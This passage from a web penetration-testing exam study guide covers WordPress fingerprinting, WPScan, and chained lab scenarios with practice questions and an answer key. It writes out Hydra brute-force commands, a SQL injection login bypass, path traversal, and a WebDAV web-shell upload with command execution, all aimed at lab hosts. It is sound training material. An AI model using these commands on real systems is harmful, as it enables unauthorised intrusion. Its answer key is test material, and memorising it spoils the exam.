implemented, which is why the technique still works.

**Memory aid.** `dir` finds paths, `vhost` finds sites, `dns` finds subdomains.
`-b` hides, `-x` adds, `-t` speeds up.

### 3.33 CMS Security

**In one line.** A content management system is a ready-made application with
plugins and themes, and the plugins and themes are where the vulnerabilities
live.

**Theory plus analogy.** The course defines a CMS as a software application or
platform that lets users create, manage and publish digital content on the web.
CMSs simplify building and maintaining sites by providing a friendly interface
for content creation, editing and organization. They are commonly targeted
because of their widespread use.

It gives four reasons to target them. Ubiquity: WordPress, Drupal and Joomla
power a significant portion of the web, so they are attractive targets.
Complexity: they are feature-rich, with plugins, themes and customization,
and that complexity introduces vulnerabilities. Regular updates: they release
patches often, and testing confirms the patches were applied. User data: they
handle sensitive data, so a breach matters.

It then lists four security concerns: vulnerabilities such as SQL injection,
XSS and CSRF; authentication and authorization, which must be robust and
correctly enforced by role; configuration issues such as misconfigurations,
default credentials and permissive settings; and plugin and theme security,
which introduces risk when third-party code is not maintained.

Think of a furnished apartment. The building is the CMS core, and it is
usually well maintained. The furniture is the plugins and themes, and it was
chosen by whoever moved in, installed once, and never checked again. When
something breaks, it is almost always the furniture.

The technical detail is the version chain. The CMS core has a version. Each
plugin has a version. Each theme has a version. A vulnerability is usually
specific to one of those versions, so enumeration is the whole game: find the
versions, match them to known issues, and test the ones that match. That is
why the methodology starts with identification and only then moves to
scanning.

**How it works.**

1. Information gathering: identify the CMS and its version, the users, the
   plugins and the themes, and enumerate directories and files.
2. Vulnerability scanning: test for common misconfigurations and scan the
   plugins and themes for known issues.
3. Authentication testing: enumerate usernames, brute force the login, and
   assess session handling for fixation and weakness.
4. Exploitation: exploit known issues in the core, the plugins or the themes.
5. Post-exploitation: establish persistence with a web shell or backdoor, and
   extract data from the CMS or the server.

**Hands-on.** The CMS is identifiable from a handful of files, and one request
per file is enough. WordPress is the example the course uses.

```bash
for p in readme.html wp-login.php wp-admin/ xmlrpc.php; do
  printf "%s " "$p"
  curl -s -o /dev/null -w "%{http_code}\n" "http://demo.ine.local/$p"
done
```

Part by part:

- The loop tries four paths that only WordPress serves.
- `readme.html` usually contains the version.
- `wp-login.php` is the login form.
- `wp-admin/` redirects to the login when you are not authenticated.
- `xmlrpc.php` is the remote procedure interface, which is often enabled and
  often abused for brute force.

Sample output shape:

```text
readme.html 200
wp-login.php 200
wp-admin/ 302
xmlrpc.php 405
```

How to read it: four hits is a WordPress site. `readme.html` with a `200` is
the version leak. `xmlrpc.php` with a `405` means the file exists but the
method is not allowed for a `GET`, which is normal and still confirms the
file. From here the methodology moves to version matching and user
enumeration.

Variations:

- `curl -s http://host/readme.html | grep -i version` reads the version
  directly.
- `curl -s http://host/?author=1` redirects to `/author/admin/` on many
  WordPress sites, which enumerates usernames.
- `curl -s http://host/wp-json/wp/v2/users` lists users through the REST API
  when it is enabled.

Mistakes:

- Scanning before fingerprinting. A plugin scan against the wrong CMS version
  produces noise and misses the real issue.
- Assuming a `403` means the file is protected. It often means the file
  exists, which is the information you wanted.

**Worked example.** The module's WordPress section follows the methodology
exactly. It starts with `nmap -Pn -sS -sV -T4 demo.ine.local`, which returns
`80/tcp open http Apache httpd 2.4.18 ((Ubuntu))`. It then runs `wpscan --url
http://demo.ine.local` to identify the version, the themes and the plugins.
Only then does it run `wpscan` with `-U admin -P` and a password list. Recon,
then scan, then authenticate. The order is the lesson.

**Lab question angle.** Expect a question that asks where most CMS
vulnerabilities are found. The answer is plugins and themes, not the core.
Expect a second question that asks the first step of the CMS methodology. The
answer is information gathering and enumeration: identify the CMS, its
version, its users, its plugins and its themes.

**Why it works and how defenders stop it.** CMS testing works because the
platform is public and the version is often visible. Defenders remove the
version, disable `xmlrpc.php` when it is unused, enforce strong passwords and
multi-factor authentication on the admin account, keep plugins to a minimum,
and update them. The last two are the ones that matter most, because an
unmaintained plugin is a permanent hole.

**Memory aid.** Core, plugin, theme, user. Four versions, and the oldest one
is the way in.

### 3.34 WordPress

**In one line.** WordPress is the most common CMS, its weaknesses are plugins,
brute force, injection and configuration, and WPScan automates the
enumeration.

**Theory plus analogy.** The course describes WordPress as one of the most
popular CMSs for building sites and applications. It is open source, so its
code is available for examination and modification. It is highly modular,
with plugins and themes. It has an intuitive interface, which makes it
accessible to non-technical users. In security testing it matters because it
is a frequent target.

It lists six common vulnerabilities: vulnerable plugins and themes, brute
force attacks, SQL injection when input validation is inadequate, XSS through
plugins, themes or custom code, CSRF when authorization is weak, and insecure
configuration through misconfigurations, weak passwords and permissive
settings.

It then gives the methodology. Information gathering: port and service
enumeration, identify the WordPress version, enumerate themes and plugins with
their versions, and perform file and directory enumeration. Vulnerability
scanning: identify common misconfigurations and run automated scanning with
WPScan. Authentication testing: brute force `/wp-admin.php` or `/wp-login.php`
and test session management. Exploitation: exploit known issues in themes and
plugins. Post-exploitation: establish persistence with a web shell or
backdoor, and exfiltrate data.

Think of a popular model of car. Because there are millions on the road,
every mechanic knows them, every fault is documented, and every spare part is
available. That is good for the owner and good for the thief. WordPress is
that car.

The technical detail is the file layout, because enumeration depends on it.
`/wp-login.php` is the login. `/wp-admin/` is the dashboard. `/wp-content/
plugins/` holds plugins. `/wp-content/themes/` holds themes. `/wp-content/
uploads/` holds media. `/xmlrpc.php` is the remote interface. `/wp-json/` is
the REST API. Each path is a known name, which is why a wordlist is barely
needed.

The second detail is that WPScan does three jobs at once: it fingerprints the
version, it enumerates users, plugins and themes, and it checks the results
against a vulnerability database. That database is the reason WPScan needs an
API token for full results, and the reason a scan without one is still useful
but incomplete.

**How it works.**

1. Confirm WordPress with a known path such as `/wp-login.php`.
2. Read the version from `readme.html`, a meta tag, or a feed.
3. Enumerate users through the REST API or the author archive.
4. Enumerate plugins and themes through `/wp-content/` paths.
5. Match each version against known issues.
6. Test authentication, then exploit what matched.

**Hands-on.** The module's three commands, in order.

```bash
sudo nmap -Pn -sS -sV -T4 demo.ine.local
```

```bash
wpscan --url http://demo.ine.local
```

```bash
wpscan --url http://demo.ine.local -U admin \
 -P /root/Desktop/wordlists/100-common-passwords.txt
```

Part by part:

- `nmap -sV` confirms the web server and the port before any web tool runs.
- `wpscan --url` runs the default enumeration: version, themes, plugins,
  users, and known vulnerabilities.
- `-U` takes a username or a list. `-P` takes a password list. Together they
  run a brute force against `/wp-login.php` or `/xmlrpc.php`.
- `--url` is required and must include the scheme.

Sample output from the nmap step:

```text
Nmap scan report for demo.ine.local (192.230.225.3)
Host is up (0.000028s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
MAC Address: 02:42:C0:E6:E1:03 (Unknown)
```

How to read it: one open port, Apache 2.4.18 on Ubuntu, and a Docker MAC
address. That is the platform. WPScan then answers the application question:
which WordPress, which plugins, which users.

Variations:

- `--enumerate vp,vt,u` limits enumeration to vulnerable plugins, vulnerable
  themes and users, which is faster than the default.
- `--passwords list.txt --usernames admin` is the long form of `-P` and `-U`.
- `--api-token TOKEN` enables the vulnerability database, which turns version
  numbers into findings.
- `--stealthy` reduces the request rate, which is how you avoid a block.

Mistakes:

- Running WPScan without `--url`. It needs the scheme and the host.
- Reading a plugin version as a vulnerability. The version is a fact. The
  finding needs a matching issue and a reachable path.

**Worked example.** The module's sequence is the methodology in three
commands. Nmap finds Apache on port 80. `wpscan --url` fingerprints the site.
`wpscan -U admin -P` tests the admin account against 100 common passwords.
The last command on the slide is cut off at the right edge, and the visible
text ends with a second wordlist name, `s3-spidering-wordlist.txt`. That looks
like an extra argument rather than a second `-P` value, so treat it as
uncertain and verify it before reproducing the command in a lab.

**Lab question angle.** Expect a question that asks which file is the
WordPress login. The answer is `/wp-login.php`, with `/wp-admin.php` also
named on the slide. Expect a second question that asks what WPScan enumerates.
The answer is the version, the users, the plugins and the themes, and the
known vulnerabilities that match them.

**Why it works and how defenders stop it.** WordPress testing works because
the platform is open, the paths are fixed and the version is often visible.
Defenders remove the version, disable `xmlrpc.php`, restrict `/wp-admin/` by
IP where possible, enforce strong passwords and multi-factor authentication,
keep plugins minimal and updated, and monitor for brute force. The plugin
inventory is the control that matters most, because an abandoned plugin is a
hole nobody is patching.

**Memory aid.** Version, users, plugins, themes. Four enumerations, one
`wpscan` run.

## 4. Chained Scenarios

Four scenarios, each one a chain of the blocks above. Read them as a sequence
of decisions, not as a list of commands. The exam asks for the next step, and
the next step depends on what the last one proved.

### 4.1 From a URL to a Flag

**The situation.** You are given `http://target.ine.local` and four flags.
You have a browser and a terminal. You know nothing else.

**Step 1: read the front page.** A `GET /` returns a page titled "CTF
Challenge" with a navigation bar reading Home, Login and About. The page is
server-rendered, so `curl` shows everything the browser sees. Three links, no
parameters, no forms on the front page.

**Step 2: enumerate paths.** The visible links are three of the four paths
that exist. Run Gobuster with `common.txt`.

```bash
gobuster dir -w /usr/share/wordlists/dirb/common.txt \
 --url http://target.ine.local
```

Four results: `/about` 200, `/login` 200, `/logout` 302, `/secured` 308. The
308 is the finding, because it names a directory that is not linked.

**Step 3: follow the directory.** A `GET /secured/` returns a directory
listing. The listing contains `flag.txt`. A `GET /secured/flag.txt` returns
`FLAG2_05b4fa9d2b1e49e2bcebf4c6aaef6a92`.

**Step 4: find the parameter.** The front page has a File Viewer that takes
`view_file?file=file1.txt`. That parameter is the second finding, because it
names a file by user input.

**Step 5: traverse.** A `GET /view_file?file=../../../../flag.txt` returns
`FLAG1_556aa9542f7d436498429d6e1fa6a230`.

**What the chain proves.** Two flags came from two different flaws, and both
were reachable from one Gobuster run. The directory listing was a server
configuration issue. The traversal was an application input issue. Neither
needed a payload more complex than a filename.

**The decision that mattered.** Stopping to read the 308 instead of moving on
to the login page. A less careful run would have treated `/secured` as a
redirect and ignored it.

### 4.2 From a Login Form to Admin

**The situation.** The login form at `/login` accepts a username and a
password. You have two wordlists and one injection payload.

**Step 1: test a wrong login.** Submit `guest:wrong` and read the response.
The page returns `Invalid username or password`. That string is the failure
condition, and it is the input Hydra needs.

**Step 2: brute force.** Run Hydra with the short username list and the
100-password list.

```bash
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
 -P /root/Desktop/wordlists/100-common-passwords.txt \
 target.ine.local http-post-form \
 "/login:username=^USER^&password=^PASS^:F=Invalid username or password"
```

The hit is `guest:butterfly1`. Log in and the profile page shows
`FLAG3_b19f2a2669e9462db4a0678a6c955301`.

**Step 3: read the profile URL.** The profile is `/profile/?name=Bob+Guest`.
The name is a parameter, and the page renders it. That is a second input, and
it is worth one test for reflected content.

**Step 4: test the login for injection.** The brief says the form behaves
oddly with unexpected input. Submit `admin' OR "1=1"; --` as the username with
any password. The response is the admin profile, which contains
`FLAG4_f370893e50bc4ef0ad9d574737e4d4c7`.

**What the chain proves.** The same form had two weaknesses. The first was a
weak credential, which is a policy problem. The second was string
concatenation in the query, which is a code problem. A brute force fix does
not fix the injection, and an injection fix does not fix the credential.

**The decision that mattered.** Trying the injection after the brute force
succeeded. It is tempting to stop when a credential works. The brief told you
there were four flags, and the fourth was not behind the guest account.

### 4.3 From an OPTIONS Header to a Web Shell

**The situation.** You have a host at `192.191.151.3` running Apache and PHP.
You have found an `/uploads/` directory.

**Step 1: ask what the directory allows.**

```bash
curl -s -X OPTIONS -D - -o /dev/null http://192.191.151.3/uploads/
```

The response includes `DAV: 1,2`, `MS-Author-Via: DAV`, and `Allow: OPTIONS,
GET, HEAD, POST, DELETE, TRACE, PROPFIND, PROPPATCH, COPY, MOVE, LOCK,
UNLOCK`. That is WebDAV with write access.

**Step 2: write a file.** Send a harmless text file first, because it proves
write access without leaving a payload behind.

```bash
echo "Hello World" > hello.txt
curl -s -o /dev/null -w "%{http_code}\n" \
 http://192.191.151.3/uploads/ --upload-file hello.txt
```

A `201` means the write succeeded.

**Step 3: confirm the file is served.** A `GET /uploads/` returns `Index of
/uploads` with `hello.txt` listed. The directory is browsable, which is a
second finding.

**Step 4: upload a shell.** Send `simple-backdoor.php` from the Kali webshell
directory. A `201` means it is there, and the listing shows it with a size of
328 bytes.

**Step 5: execute.** Request
`/uploads/simple-backdoor.php?cmd=cat+/etc/*release|`. The response body
contains `DISTRIB_RELEASE=14.04` and `PRETTY_NAME="Ubuntu 14.04.5 LTS"` inside
a `<pre>` block.

**Step 6: clean up.** Send a `DELETE` for both files. A pentest that leaves a
shell behind is a pentest that has created a vulnerability.

**What the chain proves.** The whole chain needed one header. `Allow` named
`PUT`, `PUT` wrote a file, the directory served it, and PHP executed it. No
application code was exploited. The finding is a misconfiguration with the
impact of remote code execution.

**The decision that mattered.** Sending the harmless file first. It separated
"can I write?" from "can I execute?", which are two different findings with
two different fixes.

### 4.4 From a CMS Fingerprint to a Plugin Finding

**The situation.** You have a host at `demo.ine.local`. You suspect a CMS but
you have not confirmed it.

**Step 1: confirm the platform.**

```bash
sudo nmap -Pn -sS -sV -T4 demo.ine.local
```

One open port, 80, Apache 2.4.18 on Ubuntu. That is the server, not the
application.

**Step 2: fingerprint the CMS.** Four known paths, one request each:
`readme.html`, `wp-login.php`, `wp-admin/`, `xmlrpc.php`. Four hits confirm
WordPress. `readme.html` usually names the version.

**Step 3: enumerate.** Run `wpscan --url http://demo.ine.local`. It reports
the version, the active theme, the plugins it can see, and the users it can
enumerate. Each plugin has a version, and each version is a lookup.

**Step 4: match versions to issues.** A plugin version that appears in a
public advisory is a candidate. The candidate becomes a finding only when the
plugin is reachable and the vulnerable function is used.

**Step 5: test authentication.** `wpscan -U admin -P list.txt` runs a brute
force against the login. A hit is a credential, not a compromise, until you
log in and confirm the role.

**Step 6: exploit or report.** If a plugin issue is confirmed, the next step
is the exploit for that version. If not, the report still carries the version
inventory, the user list and the weak-login result, because those are findings
on their own.

**What the chain proves.** CMS work is enumeration work. The exploit is the
last step and often the least interesting, because the version inventory
already told you what was possible.

**The decision that mattered.** Fingerprinting before scanning. A plugin scan
against the wrong CMS version produces noise, and noise in a report costs
credibility.

## 5. Exam Playbook

### 5.1 If I see X

| If I see ... | The answer is ... |
|---|---|
| A URL with `?name=value` | A parameter. Test reflection and injection |
| `Server` and `X-Powered-By` | A version fingerprint. Match to known issues |
| `Set-Cookie: PHPSESSID` | A PHP session. Check `HttpOnly` and `Secure` |
| `Allow: GET,HEAD,OPTIONS` | A read-only path. Nothing to write here |
| `Allow: ... PUT, DELETE, PROPFIND` | WebDAV. Test upload and delete |
| `DAV: 1,2` | WebDAV version 1 and 2. Full authoring set |
| `302` after a login POST | Credentials accepted. Follow `Location` |
| `200` with a login page body | Not authenticated, despite the code |
| `308` to the same path with a slash | A directory. Request it with the slash |
| `403` on a guessed path | The path exists. That is the finding |
| `Content-Type: application/json` | An API endpoint. Test the JSON parser |
| `Cache-Control: no-store` | Correct for a session page. Absence is a lead |
| A directory listing | Information disclosure. Read every filename |
| `../../` accepted in a param | Path traversal. Read a file you should not |
| A login form with no lockout | Brute force with a short list |
| `Invalid username or password` | The Hydra failure string |
| `wp-login.php` returning 200 | WordPress. Run WPScan |
| `readme.html` returning 200 | A version leak. Read it |
| A plugin name and version | A lookup against public advisories |
| `xmlrpc.php` returning 405 | The file exists. Brute force may work |

### 5.2 The ten-step checklist

1. Read the brief. Note every flag, every hint and every wordlist path.
2. Confirm the target is reachable and note the exact hostname.
3. Run one service scan to identify the platform.
4. Fetch the front page with `curl` and read the HTML, not the render.
5. Enumerate paths with Gobuster and read every status code.
6. Fetch each discovered path and note its parameters and forms.
7. Test each parameter with one benign change and one hostile change.
8. Test authentication: wrong password, then brute force, then injection.
9. Record every request and response that proves something.
10. Clean up anything you uploaded, and write down what you changed.

### 5.3 Ten traps

1. **Reading the render instead of the source.** The browser hides comments,
   hidden fields and script paths. `curl` does not.
2. **Trusting a 200.** Many applications return 200 with an error page. Read
   the body at least once per endpoint.
3. **Ignoring a 403.** It confirms the path exists, which is information.
4. **Forgetting `--path-as-is`.** `curl` collapses `../` on the client, so the
   server never sees the traversal.
5. **Using the full URL in a Hydra form argument.** Hydra wants the path only.
6. **Guessing the Hydra failure string.** Fetch the form, submit a wrong
   password, and copy the string exactly.
7. **Assuming HTTPS means secure.** It protects the wire, not the application.
8. **Treating a banner as a vulnerability.** A version is a fact. A finding
   needs a matching issue and a reachable path.
9. **Running a spider on a production site.** It is loud, it fills logs, and
   it can follow a logout link and destroy your session.
10. **Leaving an uploaded file behind.** A shell you forget is a backdoor
    someone else can use.

### 5.4 Note-taking table

Keep one row per request that proved something. The exam rewards evidence,
and this table is the evidence.

| Field | What to write |
|---|---|
| Target | Host and port, exactly as used |
| Request | Method, path, and the parameter that changed |
| Response | Status code, key header, and the line that proves it |
| Finding | The flaw in one sentence |
| Impact | What an attacker gains |
| Fix | The control that removes it |

### 5.5 Answer format

Most web questions want one of four things: a value, a path, a status code, or
a short explanation. Match the format to the question.

- A flag or a hash: copy it exactly, with no spaces and no line break.
- A path: start with the slash, and include the query string if it matters.
- A status code: the three digits only.
- An explanation: one sentence for the flaw, one for the impact, one for the
  fix. Three sentences is enough and more than most answers need.

For a dynamic value question, the answer is whatever the lab returns. Do not
guess from a screenshot. For a multiple choice question, eliminate the options
that describe a different layer: a network answer to a web question is wrong
even when it is true.

### 5.6 Time management

The exam is 48 hours and open book, which changes the strategy. You are not
being tested on memory. You are being tested on method.

- Spend the first hour reading every question and grouping them by target.
  One target often answers several questions.
- Do the easy questions first. A flag from a directory listing is worth the
  same as a flag from an exploit chain.
- When a step fails twice, change the tool, not the target. Two failed
  Gobuster runs mean the wordlist is wrong, not that the path is absent.
- Keep a running note of every credential and every path. You will reuse
  them, and the exam does not reward re-discovery.
- Leave two hours at the end for the questions you skipped. A blank answer
  scores nothing, and a wrong answer costs nothing extra.

## 6. Practice

Eighteen lab tasks and ten exam-style questions. Every task names the evidence
that proves it, because a task without evidence is a task you cannot report.

### 6.1 Lab tasks

**Task 1: Break a URL into its parts.**

Goal: name the scheme, host, port, path and query string of
`http://target.ine.local:80/view_file?file=flag.txt`.

Evidence: five labels, one per part. The scheme is `http`, the host is
`target.ine.local`, the port is `80`, the path is `/view_file`, and the query
string is `file=flag.txt`.

**Task 2: Read a response header block.**

Goal: fetch `http://192.191.151.3/` with `curl -s -D - -o /dev/null` and name
the server, the language, the session mechanism and the caching policy.

Evidence: `Server: Apache`, `X-Powered-By: PHP/5.5.9-1ubuntu4.25`,
`Set-Cookie: PHPSESSID=...`, `Cache-Control: no-store, no-cache,
must-revalidate`. Four headers, four layers.

**Task 3: Prove that HTTP is stateless.**

Goal: send two requests with no cookie jar and show that the second carries no
memory of the first.

Evidence: two `curl -v` traces, each with the same three request headers and
no `Cookie` line. Then a third request with `-b "PHPSESSID=..."` and show the
`Cookie` line appear.

**Task 4: Separate testing from pentesting.**

Goal: run Nikto against the file inclusion page and then prove the inclusion
by hand.

Evidence: the Nikto line naming the parameter, then a `curl` request that
returns a file you chose. The first is a finding, the second is a proof.

**Task 5: Write a risk statement.**

Goal: turn the `X-Powered-By: PHP/5.5.9-1ubuntu4.25` header into a risk
statement with a threat, a vulnerability, a likelihood and an impact.

Evidence: one sentence per element. The threat is public exploit code for
end-of-life PHP. The vulnerability is the unpatched runtime. The likelihood is
high because the host is reachable. The impact is code execution as the web
user.

**Task 6: Map an application to the architecture diagram.**

Goal: place Apache, PHP, MySQL and the browser on the five-box diagram from
block 3.13, and say which box each response header came from.

Evidence: a labelled diagram with one header per box. The database box has no
header, which is the correct answer.

**Task 7: Prove that client-side validation is not a control.**

Goal: find a form that refuses a value in the browser, then send that value
with `curl` and show the server accepts it.

Evidence: the browser message, then the `curl` status code and the response
body. A `302` where the browser showed an error is the proof.

**Task 8: Change the target in a request line.**

Goal: request `/about` and then `/secured/` on the same host, and explain the
difference in status.

Evidence: `200` for `/about`, `308` or `200` for `/secured/` depending on the
trailing slash. The status difference is the evidence.

**Task 9: Test the Host header.**

Goal: send the same request to an IP address with two different `Host` values
and compare the responses.

Evidence: two status and size pairs. A different size means a different
virtual host answered.

**Task 10: Enumerate methods.**

Goal: run `OPTIONS` against `/` and against `/uploads/` and list the methods
each path allows.

Evidence: `Allow: GET,HEAD,OPTIONS` for the root, and the twelve-method WebDAV
list for `/uploads/`. The second list is the finding.

**Task 11: Speak HTTP by hand.**

Goal: send a `GET` with `printf` and `nc`, with no HTTP client.

Evidence: a `200 OK` response with headers and body. The request you typed is
the proof that HTTP is text.

**Task 12: Prove the blank line matters.**

Goal: send a `POST` with a body and no `Content-Length`, then add the header
and resend.

Evidence: `411 Length Required` for the first, `302` or `200` for the second.
The blank line and the length header are the two variables.

**Task 13: Capture a login.**

Goal: log in with `curl` and capture the session cookie and the redirect.

Evidence: `302 Found`, `Location: /index.php`, and two `Set-Cookie` headers,
one for `PHPSESSID` and one for `Name`.

**Task 14: Upload a file with PUT.**

Goal: write `hello.txt` to `/uploads/` and confirm it is served.

Evidence: `201 Created` from the `PUT`, then the filename in the directory
listing or a `200` from a `GET`.

**Task 15: Delete a file with DELETE.**

Goal: remove the file you uploaded and confirm it is gone.

Evidence: a `204 No Content` or `200 OK` from the `DELETE`, then a `404` from
the `GET`.

**Task 16: Upload and execute a web shell.**

Goal: place `simple-backdoor.php` in a writable directory and run one command
through it.

Evidence: `201` from the upload, the file in the listing, and the output of
`id` or `cat /etc/*release` in the response body. The `uid=` line is the
proof.

**Task 17: Enumerate directories.**

Goal: run Gobuster against `http://target.ine.local` with `common.txt` and
classify every result by status code.

Evidence: four results with four different codes, and one sentence per result
saying what the code means.

**Task 18: Fingerprint WordPress.**

Goal: confirm WordPress, read its version, and enumerate one plugin and one
user.

Evidence: four known paths returning non-404, a version string, a plugin path
under `/wp-content/plugins/`, and a username from the REST API or the author
archive.

### 6.2 Exam-style questions

**Question 1.** A response contains `Allow: GET,HEAD,OPTIONS`. What does this
tell you about the path?

A. The path accepts uploads.
B. The path is read-only for those three methods.
C. The path is protected by authentication.
D. The server is running WebDAV.

**Question 2.** Which header lets a single IP address serve multiple websites?

A. `User-Agent`
B. `Accept`
C. `Host`
D. `Referer`

**Question 3.** What is the difference between `no-cache` and `no-store`?

A. They are the same directive.
B. `no-cache` forbids storage, `no-store` allows it.
C. `no-cache` stores but revalidates, `no-store` forbids storage.
D. `no-store` applies only to HTTPS.

**Question 4.** You send `curl -X POST demo.ine.local/login.php -d
"name=john&password=password" -v` and receive `302 Found` with `Location:
/index.php`. What does this prove?

A. The login failed.
B. The server is misconfigured.
C. The credentials were accepted and a session was created.
D. The page is cached.

**Question 5.** Which method is idempotent but not safe?

A. `GET`
B. `POST`
C. `PUT`
D. `PATCH`

**Question 6.** A Gobuster run returns `/secured (Status: 308) [Size: 251]
[--> http://target.ine.local/secured/]`. What is the next request?

A. `/secured` with a `POST`
B. `/secured/` with a `GET`
C. `/secured.php`
D. Nothing, a 308 is a dead end

**Question 7.** Which statement about HTTPS is correct?

A. It prevents SQL injection.
B. It encrypts data in transit and authenticates the server.
C. It replaces the need for input validation.
D. It hides the URL path from the server.

**Question 8.** You have `guest:butterfly1` from a Hydra run. Which flag in the
`http-post-form` argument told Hydra that an attempt failed?

A. The path
B. The body
C. The `F=` condition
D. The thread count

**Question 9.** What does `DAV: 1,2` in a response indicate?

A. The server supports HTTP/1.2.
B. The server supports WebDAV versions 1 and 2.
C. The server has two virtual hosts.
D. The response is cached for two seconds.

**Question 10.** Which is the correct order for CMS testing?

A. Exploit, scan, enumerate, authenticate
B. Enumerate, scan, authenticate, exploit
C. Authenticate, exploit, enumerate, scan
D. Scan, exploit, enumerate, authenticate

### 6.3 Answer key

**Answer 1: B.** `Allow` lists the methods the path accepts. Three read
methods and no write method means the path is read-only. A is wrong because
`PUT` is absent. C is wrong because `Allow` says nothing about authentication.
D is wrong because WebDAV advertises `DAV` and a much longer method list.

**Answer 2: C.** The `Host` header names the site the client wants, which is
how one IP serves many. `User-Agent` names the client, `Accept` names the
format, and `Referer` names the previous page.

**Answer 3: C.** `no-cache` allows storage but requires revalidation before
each use. `no-store` forbids storage entirely. They are not the same, and the
difference matters for any page with personal data.

**Answer 4: C.** A `302` with `Location: /index.php` and a `Set-Cookie` header
means the server accepted the credentials and started a session. A failed
login would return `200` with the form and an error message.

**Answer 5: C.** `PUT` is idempotent because replacing a resource twice leaves
it in the same state, and it is not safe because it changes state. `GET` is
both safe and idempotent. `POST` and `PATCH` are neither.

**Answer 6: B.** A `308` to the same path with a trailing slash means the
target is a directory. Request it with the slash. A `POST` to a directory is
not the next step, and a 308 is not a dead end.

**Answer 7: B.** HTTPS encrypts the traffic and authenticates the server with
a certificate. It does not stop SQL injection, does not replace validation,
and does not hide the path from the server that receives it.

**Answer 8: C.** The `F=` condition names the string that appears on failure.
Hydra compares each response to that string. The path and the body are the
request, and the thread count is performance.

**Answer 9: B.** `DAV: 1,2` is the WebDAV compliance header, and it means
versions 1 and 2 of the protocol are supported. It has nothing to do with
HTTP versions, virtual hosts or caching.

**Answer 10: B.** Enumerate the CMS, its version, its users, its plugins and
its themes. Scan those versions for known issues. Test authentication.
Exploit what matched. Every other order wastes time on the wrong target.

## 7. Recap Card

One line per command, with the block that explains it. This is the only place
in the guide where a command appears twice.

| Command | Block |
|---|---|
| `curl -s http://host/ \| head -20` | 3.1 |
| `curl -s -D - -o /dev/null http://host/` | 3.2 |
| `curl -s -I http://host/` | 3.3 |
| `curl -s -o /dev/null -w "%{http_code}\n" URL` | 3.4 |
| `nikto -h URL -Tuning 5 -o nikto.html -Format htm` | 3.5 |
| `curl -s -I URL \| grep -i "x-powered-by\|server"` | 3.6 |
| `curl -s -o /dev/null -w "%{http_code}\n" URL` | 3.7 |
| `curl -s -D - -o /dev/null URL \| grep -iE "^server"` | 3.8 |
| `curl -s -X POST URL -d "name=john&password=x"` | 3.9 |
| `sudo nmap -Pn -sS -sV -T4 host` | 3.10 |
| `curl -s -X POST URL -H "Content-Type: ..." -d body` | 3.11 |
| `curl -s URL \| grep -oE 'src="[^"]+"\|href="[^"]+"'` | 3.12 |
| `curl -s -D - -o /dev/null URL \| grep -iE "^(server\|x-powered)"` | 3.13 |
| `curl -s URL \| grep -c "<script"` | 3.14 |
| `printf 'GET / HTTP/1.1\r\nHost: h\r\n\r\n' \| nc h 80` | 3.15 |
| `printf 'POST /p HTTP/1.1\r\nHost: h\r\n\r\nbody' \| nc h 80` | 3.16 |
| `curl -s -w "%{http_code}\n" "URL?file=../../x"` | 3.17 |
| `curl -s -w "%{http_code} %{size_download}\n" -H "Host: h"` | 3.18 |
| `curl -s -X OPTIONS -D - -o /dev/null URL` | 3.19 |
| `curl -s -v URL 2>&1 \| grep -E "^[<>]"` | 3.20 |
| `curl -s -w "%{http_code} %{size_download}\n" URL` | 3.21 |
| `curl -s -D - -o /dev/null URL \| grep -i cache` | 3.22 |
| `curl -v URL` / `curl -I URL` / `curl -X OPTIONS URL` | 3.23 |
| `curl -s -w "%{http_code}\n" URL --upload-file f` | 3.24 |
| `curl -s "URL/shell.php?cmd=id"` | 3.25 |
| `openssl s_client -connect host:443 -servername host` | 3.26 |
| `curl -s URL \| grep -oE 'href="[^"]+"' \| sort -u` | 3.27 |
| `gobuster dir -w common.txt --url http://host` | 3.28 |
| `hydra -L users.txt -P pass.txt host http-post-form "..."` | 3.29 |
| `curl -s -X POST URL --data-urlencode "u=admin' OR 1=1"` | 3.30 |
| `curl -s -w "%{http_code} %{size_download}\n" URL/random` | 3.31 |
| `gobuster dir -u http://host -w list.txt -b 403,404,301` | 3.32 |
| `curl -s -w "%{http_code}\n" URL/wp-login.php` | 3.33 |
| `wpscan --url http://host -U admin -P list.txt` | 3.34 |

### 7.1 Flashcards

1. What is a web application? -> A program that runs on a server and is used
   through a browser, with no client installation.
2. What are the four examples the course gives? -> Social media, webmail,
   e-commerce, cloud productivity tools.
3. What does stateless mean for HTTP? -> The server keeps no memory between
   requests, so identity must travel with each one.
4. What carries identity in a stateless protocol? -> A cookie or a token, sent
   in a header on every request.
5. What are the three parts of the CIA triad? -> Confidentiality, integrity,
   availability.
6. What is the difference between security testing and pentesting? ->
   Testing finds weaknesses, pentesting exploits them.
7. What does a pentest prove that a scan does not? -> That the flaw is real,
   reachable and has impact.
8. What is a threat? -> A potential source of harm.
9. What is a risk? -> The likelihood of a threat exploiting a vulnerability,
   multiplied by the impact.
10. What is a vulnerability? -> A weakness that a threat can exploit.
11. Name four of the twelve common web threats. -> XSS, SQL injection, CSRF,
    security misconfiguration.
12. Which threat lets an attacker place executable code on a server? -> File
    upload, when the directory executes the file type.
13. What is SSRF? -> The server is made to send a request on the attacker's
    behalf, often to an internal resource.
14. What are the seven web application components? -> UI, client-side tech,
    server-side tech, databases, application logic, web servers, application
    servers.
15. What is the difference between a web server and an application server? ->
    The web server serves files and takes the request, the application server
    runs the code.
16. Name the four client-side technologies. -> HTML, CSS, JavaScript, cookies
    and local storage.
17. Why is client-side validation not a control? -> The client is under the
    user's control, so the check can be skipped.
18. Name three server-side languages from the course. -> PHP, Python, Java,
    and Ruby.
19. What is data interchange? -> Exchanging data between systems by converting
    it into a shared format.
20. What is JSON? -> A lightweight text format based on JavaScript syntax,
    used to send data between a server and an application.
21. What is XML? -> A tagged format for structured data, with custom tags and
    hierarchical structure.
22. What is REST? -> An architectural style that uses standard HTTP methods
    for data interchange.
23. What is SOAP? -> A protocol for exchanging structured information in web
    services, using XML.
24. What does a CDN do? -> Distributes static content to servers worldwide for
    performance and reliability.
25. What is the biggest source of known vulnerabilities in a modern web app?
    -> Third-party libraries, plugins and themes.
26. What does HTTP stand for? -> Hypertext Transfer Protocol.
27. What layer does HTTP run at, and over what? -> The application layer, over
    TCP.
28. What are the two HTTP versions named in the course? -> HTTP 1.0 and
    HTTP 1.1.
29. What does HTTP 1.1 add over 1.0? -> Connection reuse, multiple resources
    per connection, and the required `Host` header.
